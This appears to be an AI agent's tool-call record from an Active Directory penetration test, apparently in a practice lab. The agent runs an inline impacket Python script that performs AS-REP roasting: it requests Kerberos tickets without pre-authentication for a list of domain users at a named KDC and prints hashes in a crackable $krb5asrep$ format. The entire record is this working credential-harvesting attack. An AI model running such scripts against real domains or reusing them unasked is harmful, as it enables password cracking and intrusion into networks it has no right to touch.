# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"python3 - \u003c\u003c'PY'\nfrom impacket.krb5.kerberosv5 import getKerberosTGT\nfrom impacket.krb5.types import Principal\nDOMAIN=\"NORTH.SEVENKINGDOMS.LOCAL\"; KDC=\"192.168.56.11\"\nusers=[\"brandon.stark\",\"samwell.tarly\",\"hodor\",\"arya.stark\",\"rickon.stark\",\"jeor.mormont\",\"sansa.stark\",\"sql_svc\",\"jon.snow\",\"vagrant\"]\nfor u in users:\n    try:\n        cn=Principal(u, type=1)\n        sn=Principal(\"krbtgt/%s\"%DOMAIN, type=2)\n        tgt, cipher, oldKey, sessionKey = getKerberosTGT(cn, \"\", DOMAIN, b\"\", b\"\", b\"\", KDC, requestPAC=False, serverName=sn)\n        raw=bytes(cipher)\n        print(\"$krb5asrep$23$%s@%s:%s$%s\" % (u, DOMAIN, raw[:16].hex(), raw[16:].hex()), flush=True)\n    except Exception as e:\n        print(\"USER %-16s -\u003e %s | %s\" % (u, type(e).__name__, str(e).replace(\"\\n\",\" \")[:110]), flush=True)\nPY","identifier":"asrep_roast_int_types","timeout":180}}
```

